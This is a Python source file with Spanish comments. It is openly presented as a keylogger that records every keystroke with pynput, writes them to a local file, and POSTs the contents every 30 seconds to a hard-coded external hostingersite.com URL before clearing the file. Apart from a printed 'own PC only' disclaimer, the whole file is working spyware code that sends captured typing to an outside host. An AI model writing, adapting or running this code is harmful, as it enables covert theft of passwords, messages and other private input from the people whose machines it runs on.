import os
import time
import threading
import requests
from datetime import datetime

API_URL = "https://mediumslateblue-quail-126584.hostingersite.com /api/log.php"  # ¡TU URL AQUÍ!
SEND_EVERY = 30  # segundos
LOG_FILE = "keystrokes.txt"
MAX_SIZE = 10000  # caracteres antes de forzar envío

# === CAPTURA DE TECLAS ===
try:
    from pynput import keyboard
except ImportError:
    print("Error: 'pynput' no está instalado. Ejecuta: pip install pynput")
    exit(1)

def on_press(key):
    try:
        char = key.char
    except AttributeError:
        if key == keyboard.Key.space:
            char = ' '
        elif key == keyboard.Key.enter:
            char = '\n'
        elif key == keyboard.Key.tab:
            char = '\t'
        elif key == keyboard.Key.backspace:
            char = '[BS]'
        else:
            char = f'[{str(key).replace("Key.", "")}]'
    
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(char)

# === ENVÍO A TU API ===
def send_logs():
    while True:
        try:
            if os.path.exists(LOG_FILE):
                with open(LOG_FILE, "r", encoding="utf-8") as f:
                    content = f.read()
                if content.strip():
                    print(f"[{datetime.now().strftime('%H:%M:%S')}] Enviando {len(content)} caracteres...")
                    resp = requests.post(
                        API_URL,
                        data=content,
                        headers={"Content-Type": "text/plain; charset=utf-8"},
                        timeout=10
                    )
                    if resp.status_code == 200:
                        print(" Enviado con éxito")
                        open(LOG_FILE, "w").close()  # vaciar
                    else:
                        print(f" Error API: {resp.status_code} - {resp.text}")
        except Exception as e:
            print(f"[!] Error al enviar: {e}")
        time.sleep(SEND_EVERY)

# === INICIAR ===
if __name__ == "__main__":
    print("[*] Iniciando keylogger (solo para uso en tu propia PC)")
    print("[*] Presiona Ctrl+C en la terminal para detener (si está en primer plano)")

    # Iniciar hilo de envío
    threading.Thread(target=send_logs, daemon=True).start()

    # Iniciar listener de teclado
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()